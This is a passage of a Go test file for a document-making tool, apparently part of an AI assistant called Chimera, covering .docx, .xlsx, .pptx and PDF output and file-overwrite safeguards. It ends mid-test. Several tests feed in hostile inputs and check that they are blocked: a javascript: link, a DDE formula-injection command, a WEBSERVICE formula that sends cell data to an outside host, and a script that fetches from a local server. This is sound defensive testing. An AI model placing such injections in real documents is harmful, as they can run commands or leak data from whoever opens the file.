package main

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/xml"
	"errors"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"net/http/httptest"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"
)

// madeOf makes a document from words, with pictures in dir.
func madeOf(t *testing.T, ext, words, dir string) *madeDoc {
	t.Helper()
	d, err := (&docMaker{ctx: context.Background(), near: dir}).makeDocument(ext, words)
	if err != nil {
		t.Fatalf("%s: %v", ext, err)
	}
	return d
}

var (
	partKindRe = regexp.MustCompile(`<Override PartName="/([^"]+)"`)
	partEndRe  = regexp.MustCompile(`<Default Extension="([^"]+)"`)
	relRe      = regexp.MustCompile(`<Relationship Id="([^"]+)" Type="[^"]+" Target="([^"]+)"( TargetMode="External")?/>`)
	relUseRe   = regexp.MustCompile(`r:(?:id|embed)="([^"]+)"`)
	shapeIDRe  = regexp.MustCompile(`<(?:p:cNvPr|wp:docPr) id="(\d+)"`)
)

// soundPackage checks what every program that opens an Office file asks of it: each part whole and of a known kind,
// each pointer to something that's there, no number of a shape used twice.
func soundPackage(data []byte) error {
	z, err := zip.NewReader(bytes.NewReader(data), int64(len(data)))
	if err != nil {
		return err
	}
	parts := map[string]string{}
	for i, f := range z.File {
		r, err := f.Open()
		if err != nil {
			return err
		}
		b, err := io.ReadAll(r)
		if err != nil {
			return fmt.Errorf("%s: %w", f.Name, err)
		}
		if _, twice := parts[f.Name]; twice || i == 0 && f.Name != "[Content_Types].xml" {
			return fmt.Errorf("%s: twice, or not first", f.Name)
		}
		parts[f.Name] = string(b)
	}
	kinds, ends := map[string]bool{}, map[string]bool{}
	for _, m := range partKindRe.FindAllStringSubmatch(parts["[Content_Types].xml"], -1) {
		kinds[m[1]] = true
		if _, ok := parts[m[1]]; !ok {
			return fmt.Errorf("a kind for no part: %s", m[1])
		}
	}
	for _, m := range partEndRe.FindAllStringSubmatch(parts["[Content_Types].xml"], -1) {
		ends[m[1]] = true
	}
	for name, body := range parts {
		if end := strings.TrimPrefix(path.Ext(name), "."); name != "[Content_Types].xml" && !kinds[name] && (!ends[end] || end == "xml") {
			return fmt.Errorf("%s has no kind", name)
		}
		if !strings.HasSuffix(name, ".xml") && !strings.HasSuffix(name, ".rels") {
			continue
		}
		d := xml.NewDecoder(strings.NewReader(body))
		for {
			if _, err := d.Token(); err == io.EOF {
				break
			} else if err != nil {
				return fmt.Errorf("%s: %w", name, err)
			}
		}
		if ids := shapeIDRe.FindAllStringSubmatch(body, -1); len(ids) > 0 {
			seen := map[string]bool{}
			for _, m := range ids {
				if seen[m[1]] {
					return fmt.Errorf("%s: shape %s twice", name, m[1])
				}
				seen[m[1]] = true
			}
		}
		if strings.HasSuffix(name, ".rels") {
			continue
		}
		has := map[string]bool{}
		for _, m := range relRe.FindAllStringSubmatch(parts[path.Join(path.Dir(name), "_rels", path.Base(name)+".rels")], -1) {
			if has[m[1]] {
				return fmt.Errorf("%s: %s twice", name, m[1])
			}
			has[m[1]] = true
			if m[3] == "" {
				if _, ok := parts[path.Join(path.Dir(name), m[2])]; !ok {
					return fmt.Errorf("%s points at nothing: %s", name, m[2])
				}
			}
		}
		for _, m := range relUseRe.FindAllStringSubmatch(body, -1) {
			if !has[m[1]] {
				return fmt.Errorf("%s: no %s", name, m[1])
			}
		}
	}
	return nil
}

func mustBeSound(t *testing.T, d *madeDoc) {
	t.Helper()
	if err := soundPackage(d.data); err != nil {
		t.Fatal(err)
	}
}

const sampleReport = `# Site report

Written by **Alex** for *Acme Rentals*.
12 Orchard Lane

## What we saw

Its ~~left~~ right track is loose. See [the manual](https://example.com/manual?a=1&b=2), not [this](javascript:alert(1)).

- First with ` + "`code`" + `
  - under it
- Last

1. Lift it
   1. slowly
2. Clean it

Again:

1. Drive

- [x] Lifted
- [ ] Tightened

![The digger](digger.png)

| Part | Price |
|---|--:|
| Track | $1,250.00 |
| Bolt \| nut | $0.90 |

> Quoted

` + "```\nif a < b {\n    go()\n}\n```" + `

### Smaller

Emoji 🚜, é, 日本語, a control character` + "\x01" + ` and ![none](gone.png).
`

// quietServer is a server here that says when anything asks it for something.
func quietServer(t *testing.T, asked func()) string {
	srv := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) { asked() }))
	t.Cleanup(srv.Close)
	return srv.URL
}

func pictureFolder(t *testing.T) string {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "digger.png"), pngOf(t, cutout(400, 200)), 0o644); err != nil {
		t.Fatal(err)
	}
	return dir
}

// A Word file made from Markdown is sound, and reads back as it was written: its headings, lists that count each
// from their own number, boxes, links, tables, code.
func TestMakingAWordFile(t *testing.T) {
	dir := pictureFolder(t)
	d := madeOf(t, ".docx", sampleReport, dir)
	mustBeSound(t, d)
	if d.is != "a Word document with 3 headings, a table and a picture" || len(d.notes) != 1 || d.notes[0] != "The picture `gone.png` isn't in it: there's no such file" {
		t.Fatalf("%q %q", d.is, d.notes)
	}
	wordsAre(t, "report.docx", d.data, "a Word file's words",
		"# Site report", "Written by Alex for Acme Rentals.", "12 Orchard Lane", "# What we saw",
		"Its left right track is loose. See [the manual](https://example.com/manual?a=1&b=2), not this.",
		"- First with code", "  - under it", "- Last", "1. Lift it", "  1. slowly", "2. Clean it", "Again:", "1. Drive",
		"- [x] Lifted", "- [ ] Tightened", "[picture: The digger]",
		"| Part | Price |", "| Track | $1,250.00 |", `| Bolt \| nut | $0.90 |`,
		"Quoted", "if a < b {", "    go()", "}", "## Smaller", "Emoji 🚜, é, 日本語, a control character and [none].")
	if again := madeOf(t, ".docx", sampleReport, dir); !bytes.Equal(again.data, d.data) {
		t.Error("the same words made another file")
	}
	for _, words := range []string{"", "  \n\n"} {
		if _, err := (&docMaker{ctx: context.Background()}).makeDocument(".docx", words); err == nil || err.Error() != "there's nothing in it" {
			t.Errorf("%q: %v", words, err)
		}
	}
	// Wrapped in a fence, or with its line ends written as two letters, it's still the words that were meant; a
	// web page isn't Markdown.
	for _, words := range []string{"```markdown\n# Hi\n\n- a\n- b\n```", `# Hi\n\n- a\n- b`} {
		wordsAre(t, "hi.docx", madeOf(t, ".docx", words, "").data, "a Word file's words", "# Hi", "- a", "- b")
	}
	// Written as a web page, or a part of one, it's what that says.
	for _, words := range []string{"<!DOCTYPE html><html><head><title>x</title></head><body><h1>Hi</h1><ul><li>a</li><li>b</li></ul></body></html>", "<h1>Hi</h1>\n<ul>\n<li>a</li>\n<li>b</li>\n</ul>\n"} {
		wordsAre(t, "hi.docx", madeOf(t, ".docx", words, "").data, "a Word file's words", "# Hi", "- a", "- b")
	}
	wordsAre(t, "t.xlsx", madeOf(t, ".xlsx", "<table><tr><th>What</th><th>Cost</th></tr><tr><td>Fuel</td><td>$45.20</td></tr></table>", "").data, "an Excel file of 1 sheet, each row a line of CSV", "--- sheet 1 of 1: Sheet1, 2 rows, columns A to B ---", "What,Cost", "Fuel,45.2")
}

// An Excel file made from CSV or Markdown: numbers are numbers, dates dates, part numbers as written, and what the
// formulas come to is in it.
func TestMakingAnExcelFile(t *testing.T) {
	d := madeOf(t, ".xlsx", "Machine,Pieces,Price,Total,Bought,Share,Part\nDigger,3,\"$1,250.50\",=B2*C2,2026-01-05,12%,00123\nLoader,2,$900.00,=b3*c3,\"Feb 11, 2026\",8.5%,1234567890123456\nTotal,=SUM(B2:B3),,\"=SUM(D2,D3)\",,,\n", "")
	mustBeSound(t, d)
	if d.is != "an Excel file with 4 rows" || len(d.notes) != 1 || d.notes[0] != "Its 4 formulas worked out: D2 =B2*C2 gives $3,751.50; D3 =b3*c3 gives $1,800.00; B4 =SUM(B2:B3) gives 5; D4 =SUM(D2,D3) gives $5,551.50" {
		t.Fatalf("%q\n%s", d.is, strings.Join(d.notes, "\n"))
	}
	wordsAre(t, "sales.xlsx", d.data, "an Excel file of 1 sheet, each row a line of CSV", "--- sheet 1 of 1: Sheet1, 4 rows, columns A to G ---",
		"Machine,Pieces,Price,Total,Bought,Share,Part", "Digger,3,1250.5,3751.5,2026-01-05,12%,00123", "Loader,2,900,1800,2026-02-11,8.5%,1234567890123456", "Total,5,,5551.5",
		"[4 formulas: D2 =B2*C2, D3 =B3*C3, B4 =SUM(B2:B3), D4 =SUM(D2,D3)]")
	z, _ := zip.NewReader(bytes.NewReader(d.data), int64(len(d.data)))
	part := func(name string) string {
		for _, f := range z.File {
			if f.Name == name {
				r, _ := f.Open()
				b, _ := io.ReadAll(r)
				return string(b)
			}
		}
		return ""
	}
	if s := part("xl/worksheets/sheet1.xml"); !strings.Contains(s, `<f>B2*C2</f><v>3751.5</v>`) || !strings.Contains(s, `ySplit="1"`) || !strings.Contains(s, `<c r="E2" s=`) || !strings.Contains(s, `<v>46027</v>`) || strings.Contains(s, "00123") {
		t.Errorf("the sheet: %s", s)
	}
	if s := part("xl/styles.xml"); !strings.Contains(s, `formatCode="&quot;$&quot;#,##0.00"`) || !strings.Contains(s, "<b/>") {
		t.Errorf("its looks: %s", s)
	}

	// Several sheets, from Markdown tables or CSV under # lines, or as read_file gives them.
	d = madeOf(t, ".xlsx", "Some words.\n\n# Sales\n\n| Month | Money |\n|---|--:|\n| January | $1,200 |\n| **Total** | =SUM(B2:B2) |\n\n# Costs: 2026\nWhat,Cost\nFuel,300.25\n\n# Sales\n\nWhat | Value\n--- | ---\nLeft | =Sales!B3-'Costs: 2026'!B2\nToo | ='Costs 2026'!B2*2\n", "")
	mustBeSound(t, d)
	if d.is != "an Excel file of 3 sheets (Sales, Costs 2026, Sales 2) with 8 rows" || len(d.notes) != 2 && len(d.notes) != 3 {
		t.Fatalf("%q\n%s", d.is, strings.Join(d.notes, "\n"))
	}
	all := strings.Join(d.notes, "\n")
	for _, w := range []string{"Sales B3 =SUM(B2:B2) gives $1,200", "Sales 2 B3 ='Costs 2026'!B2*2 gives 600.5", "Sales 2 B2 =Sales!B3-'Costs: 2026'!B2 gives $899.75", "The words beside its tables aren't in it"} {
		if !strings.Contains(all, w) {
			t.Errorf("no %q in\n%s", w, all)
		}
	}
	x, err := docOf(t, "a.xlsx", d.data)
	if err != nil {
		t.Fatal(err)
	}
	back := madeOf(t, ".xlsx", strings.Join(x.lines, "\n"), "")
	if y, err := docOf(t, "b.xlsx", back.data); err != nil || !slices.Equal(slices.DeleteFunc(slices.Clone(x.lines), func(l string) bool { return strings.Contains(l, "formula") }), y.lines) {
		t.Fatalf("read and written again: %v\n%s\n%s", err, strings.Join(x.lines, "\n"), strings.Join(y.lines, "\n"))
	}

	for words, cells := range map[string]string{
		"a;b\n1,5;2.000,25\n": "a,b|1.5,2000.25",
		"a\tb\n1\t2\n":        "a,b|1,2",
		`[{"name":"Lift","days":3},{"name":"Drill","sold":true}]`: "name,days,sold|Lift,3|Drill,,TRUE",
		`{"One":[["a","b"],[1,2]]}`:                               "a,b|1,2",
		"# of machines\n3\n4\n":                                   "# of machines|3|4",
		"name,phone\nSam,+1 402 555 0100\nAlex,402-555-0101\n":    "name,phone|Sam,+1 402 555 0100|Alex,402-555-0101",
		"a,b\n12E5,1.5e3\n-,(3)\n":                                "a,b|12E5,1500|-,(3)",
		"a,b\n'=1+1,=SUM(A1\n":                                    "a,b|=1+1,=SUM(A1",
	} {
		x, err := docOf(t, "c.xlsx", madeOf(t, ".xlsx", words, "").data)
		if err != nil {
			t.Fatalf("%q: %v", words, err)
		}
		if got := strings.Join(x.lines[1:], "|"); got != cells {
			t.Errorf("%q gave %q, not %q", words, got, cells)
		}
	}
	if _, err := (&docMaker{ctx: context.Background()}).makeDocument(".xlsx", "\n"); err == nil || !strings.Contains(err.Error(), "no rows in it") {
		t.Errorf("nothing: %v", err)
	}
}

// What formulas come to, and the ones no Excel file can hold.
func TestWorkingOutFormulas(t *testing.T) {
	const sheet = "Item,Qty,Price,When,Kind\nLift,2,$10.50,2026-01-31,a\nDrill,3,$4.00,2026-02-15,b\nSaw,5,$1.25,2026-03-01,a\n,,,,\n"
	for f, want := range map[string]string{
		"SUM(B2:B4)": "10", "AVERAGE(B2:B4)": "3.33333333333333", "SUM(B2:B4)*2+1": "21", "-B2^2": "4", "2+3*4": "14", "(2+3)*4": "20", "10%*50": "5",
		"B2*C2": "$21.00", "SUM(C2:C4)": "$15.75", "C2/C3": "2.625", "B2/0": "#DIV/0!", "IFERROR(B2/0,\"none\")": "none", "B2/B5": "#DIV/0!",
		"IF(B2>1,\"many\",\"one\")": "many", "IF(A2=\"lift\",1,2)": "1", "IF(B2>5,B2/0,7)": "7", "AND(B2=2,B3=3)": "TRUE", "OR(B2=1,NOT(FALSE))": "TRUE",
		"MAX(B:B)": "5", "MIN(C2:C4)": "$1.25", "COUNT(A1:E5)": "9", "COUNTA(A1:A5)": "4", "COUNTBLANK(A1:A5)": "1", "MEDIAN(1,3,2)": "2", "PRODUCT(B2:B4)": "30",
		"ROUND(2.345,2)": "2.35", "ROUND(-2.5,0)": "-3", "ROUNDUP(2.01,1)": "2.1", "ROUNDDOWN(2.99,1)": "2.9", "INT(-1.5)": "-2", "MOD(7,3)": "1", "MOD(-1,3)": "2", "ABS(-4)": "4",
		"SUMIF(E2:E4,\"a\",B2:B4)": "7", "COUNTIF(B2:B4,\">=3\")": "2", "COUNTIF(A2:A5,\"*l*\")": "2", "SUMIFS(B2:B4,E2:E4,\"a\",B2:B4,\">2\")": "5", "AVERAGEIF(E2:E4,\"a\",B2:B4)": "3.5",
		"SUMPRODUCT(B2:B4,C2:C4)": "39.25", "VLOOKUP(\"Drill\",A2:C4,3,FALSE)": "$4.00", "VLOOKUP(\"None\",A2:C4,3,FALSE)": "#N/A", "INDEX(C2:C4,MATCH(\"Saw\",A2:A4,0))": "$1.25",
		"XLOOKUP(\"Drill\",A2:A4,B2:B4)": "3", "LARGE(B2:B4,2)": "3", "RANK(B2,B2:B4)": "3", "A2&\" x \"&B2": "Lift x 2", "CONCATENATE(A2,\"/\",A3)": "Lift/Drill", "LEFT(A3,2)": "Dr", "MID(A3,2,3)": "ril", "UPPER(A2)": "LIFT", "LEN(A3)": "5",
		"D3-D2": "15", "D2+1": "2026-02-01", "EDATE(D2,1)": "2026-02-28", "YEAR(D2)": "2026", "DATE(2026,3,0)": "2026-02-28", "EOMONTH(D2,1)": "2026-02-28",
		"SUM(D2:E2)": "2026-01-31", "nothing": "#NAME?", "1=1": "TRUE", "\"a\"\"b\"": "a\"b", "STDEV(B2:B4)": "1.52752523165195",
	} {
		sheets, _ := sheetsIn(sheet + "\"=" + strings.ReplaceAll(f, `"`, `""`) + "\"\n")
		nameSheets(sheets)
		workOut(sheets)
		x := sheets[0].rows[len(sheets[0].rows)-1][0]
		if x.kind != 'f' || x.result.says() != want {
			t.Errorf("=%s gave %q (%c), not %q", f, x.result.says(), x.kind, want)
		}
	}
	// A circle, one that leans on what isn't worked out here, and names of functions as a file has them.
	sheets, _ := sheetsIn("=B1,=A1\n=TODAY(),=A2+1\n=concat(A1:A2),=MAXIFS(A1:A2,A1:A2,\">1\")\n")
	nameSheets(sheets)
	workOut(sheets)
	r := sheets[0].rows
	if r[0][0].result.kind != 'e' || r[1][0].result.kind != 0 || r[1][1].result.kind != 0 || r[2][0].file != "_xlfn.CONCAT(A1:A2)" || r[2][1].file != `_xlfn.MAXIFS(A1:A2,A1:A2,">1")` {
		t.Errorf("%+v", r)
	}
	for f, why := range map[string]string{
		"SUM(A1": "a bracket in it isn't closed", "1+": "it ends too early", "IF(A1)": "IF needs at least 2 arguments", "ROUND(1,2,3)": "ROUND takes 2 arguments at most", "\"a": "its quotes aren't closed",
		"Other!A1": `the file has no sheet "Other"`, "[Book.xlsx]Sheet1!A1": "Excel can't read `[Book.xlsx]Sheet1!A1` in it", "cmd|' /C calc'!A0": "it reaches out of the file", "A1#": "Excel can't read it from `#` on",
		`WEBSERVICE("https://example.com/?"&A1)`: "WEBSERVICE reaches out of the file, and Chimera writes none that do", `IMAGE("https://example.com")`: "IMAGE reaches out of the file, and Chimera writes none that do",
		"SUM(A1 B1)": "Excel can't read it from `B1)` on", "3x": "Excel can't read `3x` in it", `"` + strings.Repeat("a", 300) + `"`: "words in a formula have 255 letters at most",
		strings.Repeat("(", 100) + "1" + strings.Repeat(")", 100): "it goes too deep",
	} {
		if _, _, got := checkFormula(f, namesOf([]madeSheet{{name: "Sheet1"}})); got != why {
			t.Errorf("=%.40s: %q, not %q", f, got, why)
		}
	}
	for f, file := range map[string]string{"sum(a1;b2;3)": "SUM(A1,B2,3)", " IF( A1 >= 1 , \"a;b\" , ) ": `IF(A1>=1,"a;b",)`, "sort(A1:A3)": "_xlfn._xlws.SORT(A1:A3)", "'My Sheet'!a1": "'My Sheet'!A1", "SUM(A1:INDEX(A:A,3))": "SUM(A1:INDEX(A:A,3))", "{1,2;3,4}": "{1,2;3,4}", "#N/A": "#N/A"} {
		if got, _, why := checkFormula(f, namesOf([]madeSheet{{name: "My Sheet"}})); got != file || why != "" {
			t.Errorf("=%s is %q (%s), not %q", f, got, why, file)
		}
	}
}

// A PowerPoint made from Markdown: a slide for each # line, its points, table, pictures and notes.
func TestMakingAPowerPoint(t *testing.T) {
	dir := pictureFolder(t)
	d := madeOf(t, ".pptx", "# Maple Hill\nAlex, Acme\n\n# What we rent\n\n- Diggers\n  - small\n- [Cranes](https://example.com)\n\n![A digger](digger.png)\n\nNotes: the crane is new.\n\n# Prices\n\n| Machine | A day |\n|---|--:|\n| Digger | $250 |\n\n---\n\nThe end\n", dir)
	mustBeSound(t, d)
	if d.is != "a PowerPoint of 4 slides" || len(d.notes) != 0 {
		t.Fatalf("%q %q", d.is, d.notes)
	}
	wordsAre(t, "deck.pptx", d.data, "a PowerPoint of 4 slides", "--- slide 1 of 4 ---", "# Maple Hill", "Alex, Acme", "--- slide 2 of 4 ---", "# What we rent", "- Diggers", "  - small", "- Cranes", "[picture: A digger]", "Notes: the crane is new.",
		"--- slide 3 of 4 ---", "# Prices", "| Machine | A day |", "| Digger | $250 |", "--- slide 4 of 4 ---", "The end")
	// Read and written again, it's the same slides; ## lines start slides under one # line; words that don't fit go on.
	x, _ := docOf(t, "a.pptx", d.data)
	if back := madeOf(t, ".pptx", strings.Join(x.lines, "\n"), dir); back.is != d.is {
		t.Errorf("read and written again: %s", back.is)
	}
	d = madeOf(t, ".pptx", "# Prices\n\n| Machine | A day |\n|---|--:|\n"+strings.Repeat("| Digger | $250 |\n", 20)+"\nNotes: the crane is new.\n", "") // only a table, over several slides
	if x, _ := docOf(t, "a.pptx", d.data); strings.Count(strings.Join(x.lines, "\n"), "Notes: the crane is new.") != 1 || !strings.Contains(strings.SplitN(strings.Join(x.lines, "\n"), "--- slide 2", 2)[0], "Notes: ") {
		t.Errorf("a slide that's only a table lost its notes:\n%s", strings.Join(x.lines, "\n"))
	}
	if d = madeOf(t, ".pptx", "# Deck\n\n## One\n\n- a\n\n## Two\n\n- b\n", ""); d.is != "a PowerPoint of 3 slides" {
		t.Errorf("## lines: %s", d.is)
	}
	// Written as small models write them: "Title" as it stands in the tool's words, the slides counted, a ## line for
	// each under two # lines.
	for in, want := range map[string]string{
		"# Title\n# Garden\n\n## Goals\n- a\n\n## Money\n- b\n\n## Next\n- c\n":             "# Garden|# Goals|- a|# Money|- b|# Next|- c",
		"# Title\nGarden Project\nFor the summer\n\n# Goals\n- a\n":                         "# Garden Project|For the summer|# Goals|- a",
		"# Slide 1: Garden\nBy Alex\n\n# Slide 2: Goals\n- a\n\n# Slide 3\n## Money\n- b\n": "# Garden|By Alex|# Goals|- a|# Money|- b",
		"# Title\n\n- the only words\n":                                                     "# Title|- the only words",
		"# Slide 7: what a slide is\n\n- a\n":                                               "# Slide 7: what a slide is|- a",
		"# Garden\nBy Alex\n\n# Slide 1: Goals\n- a\n\n# Slide 2: Money\n- b\n":             "# Garden|By Alex|# Goals|- a|# Money|- b",
		"# Deck\n\n# Goals\n\n## Soon\n- a\n\n## Later\n- b\n\n# Money\n\n## In\n- c\n":     "# Deck|# Goals|Soon|- a|Later|- b|# Money|In|- c",
	} {
		d := madeOf(t, ".pptx", in, "")
		mustBeSound(t, d)
		x, err := docOf(t, "deck.pptx", d.data)
		if err != nil {
			t.Fatal(err)
		}
		lines := slices.DeleteFunc(slices.Clone(x.lines), func(l string) bool { return strings.HasPrefix(l, "--- slide ") || l == "" })
		if got := strings.Join(lines, "|"); got != want {
			t.Errorf("%q: %s\nnot %s", in, got, want)
		}
	}
	// A list that counts goes on behind words, a box to tick or code between two of its lines, where PowerPoint would
	// start again; not behind a deeper list, which it counts past itself.
	d = madeOf(t, ".pptx", "# Steps\n\n1. Oil\n2. Tracks\n\n   Both of them.\n\n3. Sign\n   - here\n4. Go\n   - now\n\n     and fast\n5. Stop\n\nThen:\n\n1. Park\n2. Lock\n", "")
	mustBeSound(t, d)
	var from []string
	for _, m := range regexp.MustCompile(`startAt="(\d+)"/></a:pPr>.*?<a:t>([^<]*)`).FindAllStringSubmatch(zipPart(t, d.data, "ppt/slides/slide1.xml"), -1) {
		from = append(from, m[1]+" "+m[2])
	}
	if got := strings.Join(from, ", "); got != "1 Oil, 1 Tracks, 3 Sign, 3 Go, 5 Stop, 1 Park, 1 Lock" {
		t.Errorf("what each list starts from: %s", got)
	}
	d = madeOf(t, ".pptx", "# Long\n\n"+strings.Repeat("- "+strings.Repeat("many words ", 20)+"\n", 20), "")
	mustBeSound(t, d)
	if !strings.HasPrefix(d.is, "a PowerPoint of ") || d.is == "a PowerPoint of 1 slide" || len(d.notes) != 1 || !strings.Contains(d.notes[0], "more words than a slide holds") {
		t.Errorf("a slide too full: %s %q", d.is, d.notes)
	}
}

// Whatever is in a model's words, what's made of them is sound.
func TestDocumentsOfStrangeWordsAreSound(t *testing.T) {
	dir := pictureFolder(t)
	r := rand.New(rand.NewSource(5))
	bits := []string{"# ", "## ", "\n", "\n\n", "- ", "  - ", "1. ", "        7) ", "> ", ">> ", "| a | b |\n|---|---|\n| 1 |\n", "|", "```", "~~~\n", "**", "*", "_", "`", "[a](", "https://example.com/?a=1&b=<2>", ")", "![x](digger.png)", "![](no.png)", "---\n", "- [ ] ", "- [x] ",
		"<b>", "</w:t>", "]]>", "&amp;", "\x00", "\x0b", "\ufffe", "\u202e", "日本", "🚜", "Notes: ", "=SUM(A1:B9)", "=1/0", ",", ";", "\t", "\"", "'", "$5", "12%", "2026-12-22", "word ", strings.Repeat("long", 60), "<!-- pagebreak -->\n", "{", "[", "\\", "=A1+", "# Sales\n", "--- sheet 1 of 2: X ---\n"}
	for i := range 400 {
		var w strings.Builder
		for range r.Intn(60) {
			w.WriteString(bits[r.Intn(len(bits))])
		}
		for _, ext := range []string{".docx", ".xlsx", ".pptx"} {
			d, err := (&docMaker{ctx: context.Background(), near: dir}).makeDocument(ext, w.String())
			if err != nil {
				if strings.Contains(err.Error(), "stumbled") {
					t.Fatalf("%d %s: %v\n%q", i, ext, err, w.String())
				}
				continue
			}
			if err := soundPackage(d.data); err != nil {
				t.Fatalf("%d %s: %v\n%q", i, ext, err, w.String())
			}
		}
	}
}

// A PDF is printed by a hidden Chrome that reaches nothing outside; without one, the model hears what to write
// instead.
func TestMakingAPDF(t *testing.T) {
	dir := pictureFolder(t)
	t.Run("without a Chrome", func(t *testing.T) {
		t.Setenv("CHIMERA_CHROME", filepath.Join(dir, "none"))
		_, err := (&docMaker{ctx: context.Background()}).makeDocument(".pdf", "# Hi")
		if err == nil || err.Error() != "there's no Chrome (or Chromium, or Edge) on this computer, which Chimera prints PDFs with"+getChrome()+". Write it as .docx or .html instead" {
			t.Fatal(err)
		}
	})
	if chromePath() == "" {
		t.Skip("no Chrome here")
	}
	d := madeOf(t, ".pdf", sampleReport, dir)
	if !bytes.HasPrefix(d.data, []byte("%PDF-")) || d.is != "a PDF of 2 pages with 3 headings, a table and a picture" || len(d.notes) != 1 {
		t.Fatalf("%q %q", d.is, d.notes)
	}
	asked := 0
	srv := quietServer(t, func() { asked++ })
	d = madeOf(t, ".pdf", `<!doctype html><title>Page</title><style>@page{size:A5}</style><h1>Hi</h1><img src="digger.png"><img src="gone.png"><img src="`+srv+`/x.png"><script>fetch("`+srv+`/y");document.body.append("more")</script><div style="break-before:page">two</div>`, dir)
	if d.is != "a PDF of 2 pages" || asked != 0 || !regexp.MustCompile(`/MediaBox \[0 0 4(?:19|20)`).Match(d.data) {
		t.Fatalf("a page: %q, asked %d times", d.is, asked)
	}
	if all := strings.Join(d.notes, "\n"); !strings.Contains(all, "It names what couldn't be loaded, so that isn't in it: `gone.png`") || !strings.Contains(all, "It loads things from 127.0.0.1") {
		t.Errorf("its notes: %s", all)
	}
	ctx, stop := context.WithCancel(context.Background())
	stop()
	if _, err := (&docMaker{ctx: ctx}).makeDocument(".pdf", "# Hi"); !errors.Is(err, context.Canceled) {
		t.Errorf("stopped: %v", err)
	}
}

// write_file makes the document its name asks for, in the chat's folder or past it, and the person's own is never
// written over by the way.
func TestWriteFileMakesDocuments(t *testing.T) {
	b := newDeskBench(t)
	const at = "Documents/Chimera/My chat/"
	res, shown, bad, asked := b.call("write_file", `{"path": "letter.docx", "content": "# Offer\n\nDear Sam,\n\n- a lift\n- a drill\n"}`)
	if bad || len(asked) != 0 || !strings.HasPrefix(res, "Wrote `letter.docx` in this chat's folder: a Word document with a heading (") || !strings.HasPrefix(shown, "Wrote `letter.docx` (") {
		t.Fatalf("%s | %s", res, shown)
	}
	wordsAre(t, "letter.docx", []byte(b.read(at+"letter.docx")), "a Word file's words", "# Offer", "Dear Sam,", "- a lift", "- a drill")
	if res, _, bad, _ = b.call("write_file", `{"path": "letter.docx", "content": "Dear Sam,\n"}`); bad || !strings.HasPrefix(res, "Wrote `letter.docx` again: a Word document (") || !strings.Contains(res, "Its old version is kept for the person, at `") || strings.Contains(res, "What changed") {
		t.Fatalf("its own, again: %s", res)
	}
	if res, _, bad, _ = b.call("write_file", `{"path": "letter.docx", "content": "Dear Sam,\n"}`); bad || !strings.Contains(res, "already holds exactly that (") {
		t.Fatalf("the same again: %s", res)
	}
	if res, _, bad, _ = b.call("write_file", `{"path": "letter.docx", "content": "More.", "mode": "append"}`); !bad || !strings.Contains(res, "nothing can be added to the end of a Word document. Write it whole again") {
		t.Fatalf("added to: %s", res)
	}
	// The person's own.
	theirs := string(wordFile(t))
	b.put(at+"offer.docx", theirs)
	b.call("read_file", `{"path": "offer.docx"}`)
	if res, _, bad, _ = b.call("write_file", `{"path": "offer.docx", "content": "Mine"}`); !bad || b.read(at+"offer.docx") != theirs || !strings.Contains(res, "it isn't yours: written over, its look, its pictures and its comments would be gone. Write yours under another name, such as `offer 2.docx`, or with mode replace") {
		t.Fatalf("theirs: %s", res)
	}
	if res, _, bad, _ = b.call("write_file", `{"path": "offer.docx", "content": "Mine", "mode": "replace"}`); bad || !strings.Contains(res, "aren't in it: tell the person.") || !strings.Contains(res, "Its old version is kept for the person, at `") {
		t.Fatalf("theirs, replaced: %s", res)
	}
	if res, _, bad, _ = b.call("edit_file", `{"path": "offer.docx", "old_string": "Mine", "new_string": "Yours"}`); !bad || !strings.Contains(res, "`offer.docx` is a Word document, which edit_file can't change. Read it with read_file, and write it again whole with write_file.") {
		t.Fatalf("edited: %s", res)
	}
	// Past the chat's folder it asks, and so do its pictures; without them it's still written, and says so.
	b.answer = "no"
	if res, _, bad, asked = b.call("write_file", `{"path": "~/Downloads/sales.xlsx", "content": "a,b\n1,=A2*2\n"}`); !bad || len(asked) != 1 || b.read("Downloads/sales.xlsx") != "" {
		t.Fatalf("not allowed: %s", res)
	}
	if res, _, bad, asked = b.call("write_file", `{"path": "photo.docx", "content": "# Photo\n\n![The lift](~/Downloads/photo.png)\n"}`); bad || len(asked) != 1 || asked[0].Title == "" || !strings.Contains(res, "The picture `~/Downloads/photo.png` isn't in it: ") {
		t.Fatalf("its picture not allowed: %s %+v", res, asked)
	}
	b.answer = "once"
	b.put("Pictures/yard.png", b.read("Downloads/photo.png"))
	if res, _, bad, asked = b.call("write_file", `{"path": "photo.docx", "content": "# Photo\n\n![The lift](~/Pictures/yard.png)\n"}`); bad || len(asked) != 1 || !strings.Contains(res, "a Word document with a heading and a picture") {
		t.Fatalf("its picture allowed: %s", res)
	}
	if res, _, bad, _ = b.call("write_file", `{"path": "~/Pictures/sales.xlsx", "content": "a,b\n1,=A2*2\n"}`); bad || !strings.HasPrefix(res, "Wrote `~/Pictures/sales.xlsx`: an Excel file with 2 rows (") || !strings.Contains(res, " Its formula worked out: B2 =A2*2 gives 2.") {
		t.Fatalf("allowed: %s", res)
	}
	t.Setenv("CHIMERA_CHROME", "/nothing")
	if res, _, bad, _ = b.call("write_file", `{"path": "a.pdf", "content": "Hi"}`); !bad || !strings.Contains(res, "`a.pdf` wasn't written: there's no Chrome (or Chromium, or Edge) on this computer, which Chimera prints PDFs with"+getChrome()+". Write it as .docx or .html instead.") {
		t.Fatalf("a PDF with no Chrome: %s", res)
	}
	old := &toolSet{app: b.a, folder: b.folder, set: toolSetSite} // an older chat gets a real one too
	if res, _, bad := toolCall(t, old, "write_file", `{"path": "deck.pptx", "content": "# One\n\n- a\n\n# Two\n"}`); bad || !strings.Contains(res, "a PowerPoint of 2 slides") {
		t.Fatalf("an older chat: %s", res)
	}
}

// What a write over a file changed is said line by line, short.
func TestWhatAWriteChanged(t *testing.T) {
	many := func(n int, f func(int) string) string {
		var b strings.Builder
		for i := range n {
			b.WriteString(f(i) + "\n")
		}
		return b.String()
	}
	same := func(i int) string { return fmt.Sprint("line ", i) }
	for _, c := range [][3]string{
		{"a\nb\nc\n", "a\nx\ny\nc\n", " What changed (- was, + is now):\n```\n@@ line 2 @@\n- b\n+ x\n+ y\n```"},
